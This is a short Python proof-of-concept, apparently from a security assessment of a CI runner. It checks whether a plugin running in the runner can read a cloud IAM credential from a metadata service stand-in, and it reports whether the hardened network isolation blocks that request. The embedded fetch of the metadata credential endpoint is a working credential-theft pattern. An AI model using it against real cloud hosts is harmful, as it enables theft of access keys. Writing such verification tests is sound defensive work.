"""PoC A10 (F-09): Server-side request forgery - runner reaches the credential.

The runner shares a flat network with the metadata stand-in, so a plugin
running in the runner can read the cloud credential. The PoC runs as that
plugin. The hardened build moves the credential service onto an isolated
network, so the host no longer resolves and the request fails.
"""

from __future__ import annotations

import _poc

# Runs inside the runner, as a malicious plugin would.
FETCH = f"""
import json, urllib.request
url = "http://metadata.internal:8080/latest/meta-data/iam/security-credentials/deploy-runner-role"
req = urllib.request.Request(url, headers={{"X-Metadata-Token": "{_poc.METADATA_TOKEN}"}})
with urllib.request.urlopen(req, timeout=5) as resp:
    print(json.load(resp)["AccessKeyId"])
"""


def main() -> None:
    _poc.banner("A10: read the cloud credential from inside the runner")
    result = _poc.in_runner(FETCH)
    credential = result.stdout.strip()

    if result.returncode == 0 and credential.startswith("AKIA-FAKE"):
        print(f"recovered credential: {credential}")
        _poc.succeed("runner reached the metadata service and read the credential")
    reason = (result.stderr.strip().splitlines() or ["unknown error"])[-1]
    _poc.blocked(f"metadata service unreachable from the runner: {reason}")


if __name__ == "__main__":
    main()
